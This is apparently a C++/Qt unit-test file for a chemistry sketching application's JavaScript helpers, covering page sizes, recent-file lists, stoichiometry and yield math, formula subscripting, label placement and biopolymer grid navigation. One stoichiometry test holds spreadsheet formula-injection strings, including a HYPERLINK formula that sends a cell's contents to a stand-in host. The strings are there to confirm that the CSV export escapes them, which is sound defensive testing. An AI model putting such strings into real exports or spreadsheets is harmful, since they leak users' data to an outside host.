// The plain JavaScript helpers behind the main window (js/*.js), run without a window.
#include <cstdio>
#include <QCoreApplication>
#include <QFile>
#include <QJSEngine>

static int g_pass = 0, g_fail = 0;
#define CHECK(cond, name) do { \
    if (cond) { ++g_pass; std::printf("[PASS] %s\n", name); } \
    else { ++g_fail; std::printf("[FAIL] %s (line %d)\n", name, __LINE__); } \
} while (0)

// Loads one helper file; ".pragma library" is QML syntax and is left out.
static bool load(QJSEngine& engine, const QString& name) {
    QFile file(QStringLiteral(SKETCH_SOURCE_DIR "/js/") + name);
    if (!file.open(QIODevice::ReadOnly)) return false;
    QString text = QString::fromUtf8(file.readAll());
    text.remove(QStringLiteral(".pragma library"));
    const QJSValue result = engine.evaluate(text, name);
    if (result.isError()) std::printf("%s: %s\n", qPrintable(name), qPrintable(result.toString()));
    return !result.isError();
}

static QString run(QJSEngine& engine, const char* code) {
    return engine.evaluate(QString::fromUtf8(code)).toString();
}

static void test_pageSizes() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("PageSizes.js")), "PageSizes.js loads");
    CHECK(run(js, "nameFor(210, 297)") == QLatin1String("A4"), "210 x 297 is A4");
    CHECK(run(js, "nameFor(215.9, 279.4)") == QLatin1String("US Letter"), "215.9 x 279.4 is US Letter");
    CHECK(run(js, "sizeMm('Letter').w === 215.9 && sizeMm('Letter').h === 279.4") == QLatin1String("true"),
          "legacy Letter alias resolves to US Letter");
    CHECK(run(js, "nameFor(297, 210)").isEmpty(), "a landscape page is not reported as the portrait one");
    CHECK(run(js, "nameFor(180, 120)").isEmpty(), "a custom page has no name");
    CHECK(run(js, "basePresetFor(215.9, 279.4)") == QLatin1String("US Letter"), "basePresetFor matches portrait US Letter");
    CHECK(run(js, "basePresetFor(279.4, 215.9)") == QLatin1String("US Letter"), "basePresetFor matches rotated US Letter");
    CHECK(run(js, "basePresetFor(190.5, 338.67)") == QLatin1String("16:9 Slide"), "basePresetFor matches rotated 16:9 Slide");
    CHECK(run(js, "basePresetFor(180, 120)").isEmpty(), "basePresetFor returns empty for custom dimensions");
    CHECK(run(js, "label(297, 210)") == QLatin1String("A4 landscape"), "label of a landscape page");
    CHECK(run(js, "label(190.5, 338.67)") == QLatin1String("16:9 Slide portrait"), "label of rotated landscape preset uses portrait");
    CHECK(run(js, "label(180, 120.5)") == QString::fromUtf8("180 × 120.5 mm"), "label of a custom page");
    CHECK(run(js, "names().length === 8 && names().every(n => nameFor(sizeMm(n).w, sizeMm(n).h) === n)") == QLatin1String("true"),
          "every name gives a size that has that name");
}

static void test_recentFiles() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("RecentFiles.js")), "RecentFiles.js loads");
    CHECK(run(js, "parse('').length + parse('[]').length + parse('not json').length + parse('{}').length") == QLatin1String("0"),
          "an empty or damaged setting gives an empty list");
    CHECK(run(js, "parse(add(add('[]', 'file:///a|b.mol'), 'file:///c.mol')).join(' ; ')")
              == QLatin1String("file:///c.mol ; file:///a%7Cb.mol"), "a | in a name does not split the entry");
    CHECK(run(js, "parse(add(add('[]', 'file:///a|b.mol'), 'file:///a%7Cb.mol')).length") == QLatin1String("1"),
          "both spellings of | are one file");
    CHECK(run(js, "displayName('file:///x/a%7Cb.mol')") == QLatin1String("a|b.mol"), "the menu shows the | again");
    CHECK(run(js, "parse(add(add(add('[]', 'a'), 'b'), 'a')).join()") == QLatin1String("a,b"), "a file is listed once");
    CHECK(run(js, "let s = '[]'; for (const f of 'abcdefg') s = add(s, f); parse(s).join()") == QLatin1String("g,f,e,d,c"),
          "five files are kept");
    CHECK(run(js, "parse(remove(add(add('[]', 'a'), 'b'), 'a')).join()") == QLatin1String("b"), "a file can be removed");
    CHECK(run(js, "parse(fromJoined('file:///a%7Cb.mol|file:///c%20d.mol')).join(' ; ')")
              == QLatin1String("file:///a%7Cb.mol ; file:///c%20d.mol"), "the old joined setting is converted");
    CHECK(run(js, "fromJoined('')") == QLatin1String("[]"), "an empty old setting gives an empty list");
    CHECK(run(js, "displayName('file:///x/c%20d.mol')") == QLatin1String("c d.mol"), "the menu shows the file name");
}

static void test_stoichiometryMath() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("Stoichiometry.js")), "Stoichiometry.js loads");
    run(js,
        "var comps = ["
        "  { index: 0, role: 'Reactant', name: 'Salicylic acid', formula: 'C7H6O3', mw: 138.121 },"
        "  { index: 1, role: 'Reactant', name: 'Acetic anhydride', formula: 'C4H6O3', mw: 102.089 },"
        "  { index: 2, role: 'Product',  name: 'Aspirin', formula: 'C9H8O4', mw: 180.157 },"
        "  { index: 3, role: 'Product',  name: 'Acetic acid', formula: 'C2H4O2', mw: 60.052 }"
        "];"
        "var st = createDefaultState();"
        "var c0 = recalculate(comps, st);"
        "st = setEquiv(comps, st, c0.rows[1].key, 1.50);"
        "st = setSpec(st, c0.rows[1].key, '1.08 g/mL');"
        "st = setActualMg(st, c0.rows[2].key, '1530.0');"
        "var c1 = recalculate(comps, st);");

    CHECK(run(js, "c0.rows[0].isLimiting && Math.abs(c0.rows[0].massMg - 1381.21) < 0.05") == QLatin1String("true"),
          "default 10 mmol limiting salicylic acid mass is ~1381.21 mg");
    CHECK(run(js, "Math.abs(c1.rows[1].mmol - 15.0) < 1e-6 && Math.abs(c1.rows[1].massMg - 1531.335) < 0.05") == QLatin1String("true"),
          "1.50 equiv acetic anhydride gives 15.0 mmol and ~1531.3 mg");
    CHECK(run(js, "c1.rows[1].volMl !== null && c1.rows[1].volMl.toFixed(2) === '1.42'") == QLatin1String("true"),
          "acetic anhydride density 1.08 g/mL gives 1.42 mL");
    CHECK(run(js, "Math.abs(computeVolumeMl(15.0, 1531.335, '2.0 M') - 7.5) < 1e-6") == QLatin1String("true"),
          "molarity 2.0 M at 15.0 mmol gives 7.50 mL");
    CHECK(run(js, "c1.rows[2].yieldPct !== null && c1.rows[2].yieldPct.toFixed(1) === '84.9'") == QLatin1String("true"),
          "1530.0 mg actual aspirin gives 84.9% yield");

    CHECK(run(js,
              "var st2 = setMassMg(comps, st, c1.rows[0].key, 138.121, 2762.42);"
              "var c2 = recalculate(comps, st2);"
              "Math.abs(c2.baseMmol - 20.0) < 0.01 && Math.abs(c2.rows[1].mmol - 30.0) < 0.01") == QLatin1String("true"),
          "editing limiting mass scales all rows proportionally");
    CHECK(run(js,
              "var csv = toCsv(c1, 'Balanced (C11H12O6 · Charge 0)');"
              "var txt = toCanvasText(c1, 'Balanced (C11H12O6 · Charge 0)');"
              "csv.indexOf('C9H8O4') !== -1 && csv.indexOf('84.9') !== -1 && txt.indexOf('Aspirin') !== -1 && txt.indexOf('84.9%') !== -1") == QLatin1String("true"),
          "toCsv and toCanvasText include formulas and yield");
    CHECK(run(js,
              "var evil = [_csvField('=HYPERLINK(\"http://x/?\"&A1,\"click\")'), _csvField('+1+2'), _csvField('-cmd'),"
              " _csvField('@SUM(A1)'), _csvField('\\tx'), _csvField('\\rx'), _csvField('-1.50'), _csvField('Aspirin')];"
              "evil[0] === '\"\\'=HYPERLINK(\"\"http://x/?\"\"&A1,\"\"click\"\")\"' && evil[1] === \"'+1+2\" && evil[2] === \"'-cmd\""
              " && evil[3] === \"'@SUM(A1)\" && evil[4] === \"'\\tx\" && evil[5] === '\"\\'\\rx\"' && evil[6] === '-1.50' && evil[7] === 'Aspirin'")
              == QLatin1String("true"),
          "CSV fields starting with = + - @ tab or CR are prefixed with ' (numbers untouched)");

    // Regression: same-formula products keep identity across reorder, delete, min-AtomId edit, and validation
    run(js,
        "var dup = ["
        "  { index: 0, role: 'Reactant', name: 'A', formula: 'C4H8O', mw: 72.107, atomIds: [100, 101] },"
        "  { index: 1, role: 'Product',  name: 'P1', formula: 'C4H8O', mw: 72.107, atomIds: [1, 2, 3] },"
        "  { index: 2, role: 'Product',  name: 'P2', formula: 'C4H8O', mw: 72.107, atomIds: [10, 11, 12] }"
        "];"
        "var ds = createDefaultState();"
        "var dc0 = recalculate(dup, ds);"
        "ds = reconcileState(dup, ds);"
        "ds = setActualMg(ds, dc0.rows[1].key, '800.0');"
        "ds = setActualMg(ds, dc0.rows[2].key, '1530.0');"
        "var dcReordered = recalculate([dup[0], dup[2], dup[1]], ds);"
        "var dcDeleted = recalculate([dup[0], dup[2]], ds);"
        "var dupEdited = [dup[0], { index: 1, role: 'Product', name: 'P2', formula: 'C4H8O', mw: 72.107, atomIds: [11, 12] }];"
        "var dcEdited = recalculate(dupEdited, ds);"
        "var dsBad = setActualMg(ds, dc0.rows[2].key, '-50');"
        "var dsBad2 = setActualMg(dsBad, dc0.rows[2].key, 'abc');"
        "var dsComma = setActualMg(dsBad2, dc0.rows[2].key, '12,5');");
    CHECK(run(js, "dcReordered.rows[1].actualMg === '1530.0' && dcReordered.rows[2].actualMg === '800.0'") == QLatin1String("true"),
          "reordering same-formula products preserves each row's actualMg");
    CHECK(run(js, "dcDeleted.rows[1].actualMg === '1530.0'") == QLatin1String("true"),
          "deleting first of two same-formula products preserves survivor's actualMg");
    CHECK(run(js, "dcEdited.rows[1].key === 'comp:11' && dcEdited.rows[1].actualMg === '1530.0'") == QLatin1String("true"),
          "deleting lowest AtomId migrates saved entry via Jaccard overlap");
    CHECK(run(js, "dsBad.entries[dc0.rows[2].key].actualMg === '1530.0' && dsBad2.entries[dc0.rows[2].key].actualMg === '1530.0' && dsComma.entries[dc0.rows[2].key].actualMg === '12.5'") == QLatin1String("true"),
          "invalid negative/non-numeric actualMg rejected and comma decimal normalized");
    CHECK(run(js, "computeVolumeMl(10.0, 0.0, '1.08 g/mL') === null") == QLatin1String("true"),
          "density volume returns null when massMg is 0 (e.g. mw == 0 catalyst)");
    CHECK(run(js, "parseReagentSpec('500 mM').kind === 'invalid'") == QLatin1String("true"),
          "unsupported reagent spec unit flagged invalid");

    // Regression: deleted inactive entry excluded from Pass 3 reload migration, still restored on Undo
    run(js,
        "var rComps = ["
        "  { index: 0, role: 'Reactant', name: 'R1', formula: 'C4H8O', mw: 72.107, atomIds: [1, 2, 3] },"
        "  { index: 1, role: 'Reactant', name: 'R2', formula: 'C4H8O', mw: 72.107, atomIds: [4, 5, 6] }"
        "];"
        "var rSt = reconcileState(rComps, createDefaultState());"
        "rSt = setSpec(rSt, 'comp:1', '1.0 M');"
        "rSt = setSpec(rSt, 'comp:4', '2.0 M');"
        "rSt = reconcileState([rComps[1]], rSt);"
        "var reloaded = [{ index: 0, role: 'Reactant', name: 'R2', formula: 'C4H8O', mw: 72.107, atomIds: [10, 11, 12] }];"
        "var cReload = recalculate(reloaded, rSt);"
        "var cUndo = recalculate(rComps, rSt);");
    CHECK(run(js, "cReload.rows[0].spec === '2.0 M' && cReload.rows[0].volMl !== null && cReload.rows[0].volMl.toFixed(2) === '5.00'") == QLatin1String("true"),
          "reload migration skips deleted inactive entry and keeps survivor's 2.0 M spec");
    CHECK(run(js, "cUndo.rows[0].spec === '1.0 M' && cUndo.rows[1].spec === '2.0 M'") == QLatin1String("true"),
          "undo restores deleted component's 1.0 M spec by AtomId match");

    // Regression: deactivateEntries on invalid/empty reaction prevents Pass 3 inheritance
    run(js,
        "var clearedSt = deactivateEntries(rSt);"
        "var freshComp = [{ index: 0, role: 'Reactant', name: 'NewR', formula: 'C4H8O', mw: 72.107, atomIds: [50, 51, 52] }];"
        "var cFresh = recalculate(freshComp, clearedSt);"
        "var cRestored = recalculate(rComps, clearedSt);");
    CHECK(run(js, "cFresh.rows[0].spec === '' && cRestored.rows[0].spec === '1.0 M'") == QLatin1String("true"),
          "deactivateEntries blocks Pass 3 inheritance for fresh molecules while keeping Undo");

    // Regression: selection-scoped spliceStructures replacement keeps entered values
    // even when untouched components match in Pass 1.
    run(js,
        "var selBase = ["
        "  { index: 0, role: 'Reactant', name: 'Lim', formula: 'C7H6O3', mw: 138.121, atomIds: [1, 2, 3] },"
        "  { index: 1, role: 'Reactant', name: 'Reag', formula: 'C4H6O3', mw: 102.089, atomIds: [4, 5, 6] },"
        "  { index: 2, role: 'Product',  name: 'Prod', formula: 'C9H8O4', mw: 180.157, atomIds: [7, 8, 9] }"
        "];"
        "var selSt = reconcileState(selBase, createDefaultState());"
        "selSt = setEquiv(selBase, selSt, 'comp:4', 2.0);"
        "selSt = setSpec(selSt, 'comp:4', '2.0 M');"
        "var selReplaced = ["
        "  selBase[0],"
        "  { index: 1, role: 'Reactant', name: 'Reag', formula: 'C4H6O3', mw: 102.089, atomIds: [50, 51, 52] },"
        "  selBase[2]"
        "];"
        "var cSel = recalculate(selReplaced, selSt);");
    CHECK(run(js, "cSel.rows[1].key === 'comp:50' && Math.abs(cSel.rows[1].equiv - 2.0) < 1e-6 && cSel.rows[1].spec === '2.0 M'") == QLatin1String("true"),
          "selection-scoped replacement migrates equiv and spec when other components match in Pass 1");

    // Regression: ambiguous 1-vs-2 unmatched bucket refuses stealing values.
    run(js,
        "var ambSt = reconcileState(rComps, createDefaultState());"
        "ambSt = setSpec(ambSt, 'comp:1', '1.0 M');"
        "ambSt = setSpec(ambSt, 'comp:4', '2.0 M');"
        "var ambNext = [{ index: 0, role: 'Reactant', name: 'Only', formula: 'C4H8O', mw: 72.107, atomIds: [90, 91, 92] }];"
        "var cAmb = recalculate(ambNext, ambSt);");
    CHECK(run(js, "cAmb.rows[0].spec === ''") == QLatin1String("true"),
          "ambiguous 1-vs-2 unmatched bucket does not steal deleted entry values");

    // Regression: product equivalents scale theoretical yield (N2O4 -> 2 NO2).
    run(js,
        "var prodComps = ["
        "  { index: 0, role: 'Reactant', name: 'N2O4', formula: 'N2O4', mw: 92.011, atomIds: [1, 2] },"
        "  { index: 1, role: 'Product',  name: 'NO2',  formula: 'NO2',  mw: 46.0055, atomIds: [3, 4] }"
        "];"
        "var pSt = reconcileState(prodComps, createDefaultState());"
        "pSt = setEquiv(prodComps, pSt, 'comp:3', 2.0);"
        "pSt = setActualMg(pSt, 'comp:3', '920.11');"
        "var cProd = recalculate(prodComps, pSt);");
    CHECK(run(js, "Math.abs(cProd.rows[1].mmol - 20.0) < 1e-6 && Math.abs(cProd.rows[1].yieldPct - 100.0) < 0.05") == QLatin1String("true"),
          "product equiv 2.0 gives 20.0 mmol theoretical and 100.0% yield");

    // Regression: two same-formula reactants preserve A vs B specs across single-reactant replacement and full reload.
    run(js,
        "var dupBase = ["
        "  { index: 0, role: 'Reactant', name: 'IsoA', formula: 'C4H10O', mw: 74.12, atomIds: [1, 2] },"
        "  { index: 1, role: 'Reactant', name: 'IsoB', formula: 'C4H10O', mw: 74.12, atomIds: [3, 4] },"
        "  { index: 2, role: 'Product',  name: 'Prod', formula: 'C4H8O',  mw: 72.11, atomIds: [5, 6] }"
        "];"
        "var dupSt = reconcileState(dupBase, createDefaultState());"
        "dupSt = setSpec(dupSt, 'comp:1', 'spec-A');"
        "dupSt = setSpec(dupSt, 'comp:3', 'spec-B');"
        "var dupReplaced = ["
        "  { index: 0, role: 'Reactant', name: 'IsoA', formula: 'C4H10O', mw: 74.12, atomIds: [101, 102] },"
        "  dupBase[1],"
        "  dupBase[2]"
        "];"
        "var dupAfterOne = recalculate(dupReplaced, dupSt);"
        "var dupSt1 = reconcileState(dupReplaced, dupSt);"
        "var dupReload = ["
        "  { index: 0, role: 'Reactant', name: 'IsoA', formula: 'C4H10O', mw: 74.12, atomIds: [201, 202] },"
        "  { index: 1, role: 'Reactant', name: 'IsoB', formula: 'C4H10O', mw: 74.12, atomIds: [203, 204] },"
        "  { index: 2, role: 'Product',  name: 'Prod', formula: 'C4H8O',  mw: 72.11, atomIds: [205, 206] }"
        "];"
        "var dupAfterReload = recalculate(dupReload, dupSt1);");
    CHECK(run(js, "dupAfterOne.rows[0].spec === 'spec-A' && dupAfterOne.rows[1].spec === 'spec-B' && dupAfterReload.rows[0].spec === 'spec-A' && dupAfterReload.rows[1].spec === 'spec-B'") == QLatin1String("true"),
          "same-formula reactants preserve A vs B specs without swapping across replacement and reload");

    // Regression: setLimiting keeps weighed bench mmol/mg and renormalizes non-product equivalents.
    run(js,
        "var limComps = ["
        "  { index: 0, role: 'Reactant', name: 'A', formula: 'C2H6O', mw: 46.07, atomIds: [1, 2] },"
        "  { index: 1, role: 'Reactant', name: 'B', formula: 'C2H4O2', mw: 60.05, atomIds: [3, 4] },"
        "  { index: 2, role: 'Product',  name: 'P', formula: 'C4H8O2', mw: 88.11, atomIds: [5, 6] }"
        "];"
        "var limSt = reconcileState(limComps, createDefaultState());"
        "limSt = setMmol(limComps, limSt, 'comp:1', 10.0);"
        "limSt = setEquiv(limComps, limSt, 'comp:3', 2.0);"
        "var limSwitched = setLimiting(limComps, limSt, 'comp:3');"
        "var limCalc = recalculate(limComps, limSwitched);");
    CHECK(run(js, "limCalc.limitingKey === 'comp:3' && Math.abs(limCalc.rows[0].mmol - 10.0) < 1e-6 && Math.abs(limCalc.rows[1].mmol - 20.0) < 1e-6 && Math.abs(limCalc.rows[0].equiv - 0.5) < 1e-6 && Math.abs(limCalc.rows[1].equiv - 1.0) < 1e-6") == QLatin1String("true"),
          "setLimiting preserves bench mmol and renormalizes non-product equivalents");
}

static void test_textFormatting() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("TextFormatting.js")), "TextFormatting.js loads");
    CHECK(run(js, "toggleSubscript('C9H8O4', 1, 2).text") == QString::fromUtf8("C₉H8O4"),
          "toggleSubscript converts selected digit to subscript");
    CHECK(run(js, "toggleSubscript('C₉H8O4', 1, 2).text") == QLatin1String("C9H8O4"),
          "toggleSubscript toggles subscript digit back to ASCII");
    CHECK(run(js, "toggleSuperscript('SO42-', 3, 5).text") == QString::fromUtf8("SO4²⁻"),
          "toggleSuperscript converts charge digits and minus sign");
    CHECK(run(js, "toggleFormulaSubscripts('Formula: C9H8O4\\nMW: 180.157 g/mol')")
              == QString::fromUtf8("Formula: C₉H₈O₄\nMW: 180.157 g/mol"),
          "toggleFormulaSubscripts subscripts formulas without touching numeric properties");
    CHECK(run(js, "toggleFormulaSubscripts('Formula: C₉H₈O₄\\nMW: 180.157 g/mol')")
              == QLatin1String("Formula: C9H8O4\nMW: 180.157 g/mol"),
          "toggleFormulaSubscripts toggles formula subscripts back to ASCII");
    CHECK(run(js, "insertAtSelection('H2O', 3, 3, ' →').text") == QString::fromUtf8("H2O →"),
          "insertAtSelection inserts snippet cleanly");
    CHECK(run(js, "effectiveFontSizePt(null, 10.5) === 10.5 && formatFontSizePt(10) === '10' && formatFontSizePt(10.5) === '10.5' && formatFontSizePt(11.4) === '11.4'") == QLatin1String("true"),
          "effectiveFontSizePt and formatFontSizePt preserve fractional point sizes");
    CHECK(run(js, "Math.abs(effectivePixelSize(20, 7.6, 1.0, 8.0, 24.0) - 16.0) < 1e-6") == QLatin1String("true"),
          "effectivePixelSize scales linearly from 10pt baseline");
    CHECK(run(js, "cssFontString(true, true, 12, 'Times New Roman')") == QLatin1String("italic bold 12px \"Times New Roman\", sans-serif"),
          "cssFontString quotes multi-word family name");
    CHECK(run(js, "composeProbeText('', '', 0) === 'M' && composeProbeText('', 'あいう', 0) === 'あいう ' && composeProbeText('A\\nBC', 'XYZ', 1) === 'AXYZ\\nBC ' && composeProbeText('Hi', null, NaN) === 'Hi '") == QLatin1String("true"),
          "composeProbeText splices IME preeditText at cursor and preserves empty fallback");
    run(js,
        "var cm = {};"
        "cm = recordCheckRequest(cm, 1, 0, true, 1, 0);"
        "var curCfg = 1;"
        "var expId = 2;"
        "cm = recordCheckRequest(cm, 2, 1, true, expId, 0);"
        "for (var q = 3; q <= 75; ++q) { cm = recordCheckRequest(cm, q, 1, false, expId, 10); }"
        "var showA = canShowCheckFinished(cm, 1, expId, curCfg);"
        "var repA = consumeCheckIssuesReply(cm, 1, expId, curCfg);"
        "var showB = canShowCheckFinished(cm, 2, expId, curCfg);"
        "var repB = consumeCheckIssuesReply(cm, 2, expId, curCfg);"
        "var repMissing = consumeCheckIssuesReply(cm, 999, 0, curCfg);"
        "var liveKept = (cm[10] !== undefined && cm[10].rev === 1);"
        "var repLiveStale = consumeCheckIssuesReply(cm, 10, 0, 2);");
    CHECK(run(js, "!showA && repA.kind === 'ignore' && !repA.clearExplicit && !repA.clearPending && showB && repB.kind === 'explicit' && repB.rev === 1 && repMissing.kind === 'ignore' && liveKept && repLiveStale.kind === 'ignore'") == QLatin1String("true"),
          "check tracker rejects superseded/evicted/missing/stale replies fail-closed without touching active check");
    CHECK(run(js,
              "(function() {"
              "  var init = formatInitialAtomFormula({ element: 'O', label: 'O', radical: 102, charge: 0, isotope: 0, implicitHCount: 0, explicitValence: -1 });"
              "  var tsInit = formatInitialAtomFormula({ element: 'Ts', label: 'Ts', charge: 0, isotope: 0, implicitHCount: 1, explicitValence: -1 });"
              "  var acInit = formatInitialAtomFormula({ element: 'Ac', label: 'Ac', charge: 0, isotope: 0, implicitHCount: 0, explicitValence: -1 });"
              "  var prInit = formatInitialAtomFormula({ element: 'Pr', label: 'Pr', charge: 0, isotope: 0, implicitHCount: 0, explicitValence: -1 });"
              "  return init === 'O' && tsInit === '[Ts]' && acInit === '[Ac]' && prInit === '[Pr]' &&"
              "         isNoOpAtomFormulaCommit(5, init, 'O', false) === true &&"
              "         isNoOpAtomFormulaCommit(5, init, 'OH', false) === false &&"
              "         isNoOpAtomFormulaCommit(5, init, 'O', true) === false &&"
              "         isNoOpAtomFormulaCommit(-1, '', '', false) === false;"
              "})()") == QLatin1String("true"),
          "formatInitialAtomFormula brackets Ac/Pr/Ts and no-op atom formula commits are detected cleanly");
    CHECK(run(js,
              "(function() {"
              "  var snap = { active: true, preText: 'H2O', preAuto: false, postText: 'H\\u2082O', postAuto: true };"
              "  var undone = syncFormulaToggleState(snap, 'H2O', true);"
              "  var redone = syncFormulaToggleState(undone, 'H\\u2082O', false);"
              "  var s1 = recordFormulaToggleState(null, 'H2O', false, 'H\\u2082O', true);"
              "  var sEdit = syncFormulaToggleState(s1, 'H\\u2082O2', true);"
              "  var sUndo1 = syncFormulaToggleState(sEdit, 'H\\u2082O', true);"
              "  var sUndo2 = syncFormulaToggleState(sUndo1, 'H2O', true);"
              "  var sRedo = syncFormulaToggleState(sUndo2, 'H\\u2082O', false);"
              "  var m1 = syncFormulaToggleState(s1, 'H', true);"
              "  var m2 = syncFormulaToggleState(m1, 'H2', true);"
              "  var m3 = syncFormulaToggleState(m2, 'H2O', true);"
              "  var c1 = recordFormulaToggleState(null, 'H2O', true, 'H\\u2082O', false);"
              "  var c2 = recordFormulaToggleState(c1, 'H\\u2082O', false, 'H2O', false);"
              "  var cu1 = syncFormulaToggleState(c2, 'H\\u2082O', false, -1);"
              "  var cu2 = syncFormulaToggleState(cu1, 'H2O', false, -1);"
              "  var cu2Def = syncFormulaToggleState(cu1, 'H2O', false);"
              "  var cr2 = syncFormulaToggleState(cu1, 'H2O', false, 1);"
              "  var revSnap = { active: true, preText: 'H\\u2082O', preAuto: true, postText: 'H2O', postAuto: false };"
              "  var revUndone = syncFormulaToggleState(revSnap, 'H\\u2082O', false);"
              "  return undone.active && undone.autoFormat === false &&"
              "         redone.active && redone.autoFormat === true &&"
              "         sEdit.active && sEdit.autoFormat === true &&"
              "         sUndo1.active && sUndo1.autoFormat === true &&"
              "         sUndo2.active && sUndo2.autoFormat === false &&"
              "         sRedo.active && sRedo.autoFormat === true &&"
              "         m3.active && m3.autoFormat === true &&"
              "         cu1.autoFormat === false && cu1.cursor === 1 &&"
              "         cu2.autoFormat === true && cu2.cursor === 0 &&"
              "         cu2Def.autoFormat === true && cu2Def.cursor === 0 &&"
              "         cr2.autoFormat === false && cr2.cursor === 2 &&"
              "         revUndone.active && revUndone.autoFormat === true;"
              "})()") == QLatin1String("true"),
          "syncFormulaToggleState restores autoFormat across direct/intervening/chained Ctrl+Z and Ctrl+Y without false flips");
}

// A CIP descriptor beside a labelled atom (e.g. the "H" of a CH stereocentre, which
// used to read "HR") must never overlap the atom's label box, whatever the bonds.
static void test_cipDescriptorPlacement() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("TextFormatting.js")), "TextFormatting.js loads for CIP placement");
    // Label box of "H" (pill half extents) and an "R" mark, in canvas px.
    const char* sweep =
        "(function() {"
        "  var lw = 9, lh = 10, mw = 4, mh = 6, bad = 0, n = 0;"
        "  var sets = [[], [0], [Math.PI], [Math.PI / 2], [-Math.PI / 2],"
        "              [0, 2 * Math.PI / 3, -2 * Math.PI / 3],"
        "              [Math.PI / 6, Math.PI * 5 / 6, -Math.PI / 2],"
        "              [0, Math.PI / 2, Math.PI, -Math.PI / 2]];"
        "  for (var r = 0; r < 72; r++) {"
        "    var t = r * Math.PI / 36; sets.push([t]); sets.push([t, t + 2.1, t - 2.1]); sets.push([t, t + 0.3]);"
        "  }"
        "  for (var i = 0; i < sets.length; i++) {"
        "    var c = floatingMarkCenter(100, 50, lw, lh, mw, mh, sets[i], 1); n++;"
        "    if (boxesOverlap(100, 50, lw, lh, c.x, c.y, mw, mh)) bad++;"
        "  }"
        "  return bad === 0 && n > 200;"
        "})()";
    CHECK(run(js, sweep) == QLatin1String("true"),
          "a CIP descriptor never overlaps the atom label box for any bond layout");
    CHECK(run(js, "boxesOverlap(0, 0, 9, 10, 10, 0, 4, 6)") == QLatin1String("true"),
          "setup: the old inline position (right next to the H) does overlap");
    CHECK(run(js, "(function(){ var c = floatingMarkCenter(0, 0, 9, 10, 4, 6, [Math.PI], 1);"
                  " return c.x > 0 && Math.abs(c.y) < 1e-6; })()") == QLatin1String("true"),
          "with one bond to the left the descriptor goes to the open right side");
}

static void test_biopolymerUi() {
    QJSEngine js;
    CHECK(load(js, QStringLiteral("BiopolymerUi.js")), "BiopolymerUi.js loads");
    CHECK(run(js, "directionLabel('PEPTIDE')") == QString::fromUtf8("N\u2192C"),
          "directionLabel returns N->C for peptide");
    CHECK(run(js, "directionLabel('DNA')") == QString::fromUtf8("5'\u21923'"),
          "directionLabel returns 5'->3' for DNA");
    CHECK(run(js, "directionLabel('RNA')") == QString::fromUtf8("5'\u21923'"),
          "directionLabel returns 5'->3' for RNA");
    CHECK(run(js, "statusBadge(false, true, false, 0).tone") == QLatin1String("neutral"),
          "statusBadge reports neutral for empty workspace");
    CHECK(run(js, "statusBadge(true, false, false, 1).tone") == QLatin1String("error"),
          "statusBadge reports error when active chain invalidated");
    CHECK(run(js, "statusBadge(true, false, true, 2).tone") == QLatin1String("warning"),
          "statusBadge reports warning when another chain has issues");
    CHECK(run(js, "statusBadge(true, true, true, 0).tone") == QLatin1String("success"),
          "statusBadge reports success when synced");
    CHECK(run(js, "isSameRowAdjacent(0, 1, 4) === true && isSameRowAdjacent(3, 4, 4) === false && isSameRowAdjacent(2, 1, 4) === false") == QLatin1String("true"),
          "isSameRowAdjacent rejects row wrap and reverse indices");
    CHECK(run(js, "navigateGrid2D(0, 10, 4, 'Right') === 1 && navigateGrid2D(0, 10, 4, 'Left') === 0 && navigateGrid2D(2, 10, 4, 'Down') === 6 && navigateGrid2D(2, 10, 4, 'Up') === 2 && navigateGrid2D(8, 10, 4, 'Down') === 8 && navigateGrid2D(5, 10, 4, 'Home') === 0 && navigateGrid2D(5, 10, 4, 'End') === 9") == QLatin1String("true"),
          "navigateGrid2D handles 2D arrows, Home, End, and stationary vertical boundaries");
    CHECK(run(js, "computeRangeIndices(10, 5, 2, true).join(',') === '2,3,4,5' && computeRangeIndices(10, 5, 2, false).join(',') === '2'") == QLatin1String("true"),
          "computeRangeIndices supports Shift-range and single selection");
    CHECK(run(js, "resolveRestoredFocusPos(5, 3) === 3 && resolveRestoredFocusPos(0, 3) === 1 && resolveRestoredFocusPos(2, 0) === -1") == QLatin1String("true"),
          "resolveRestoredFocusPos clamps cleanly to surviving count");
}

int main(int argc, char** argv) {
    QCoreApplication app(argc, argv);
    test_pageSizes();
    test_recentFiles();
    test_stoichiometryMath();
    test_textFormatting();
    test_cipDescriptorPlacement();
    test_biopolymerUi();
    std::printf("\nSummary: %d passed, %d failed.\n", g_pass, g_fail);
    return g_fail == 0 ? 0 : 1;
}
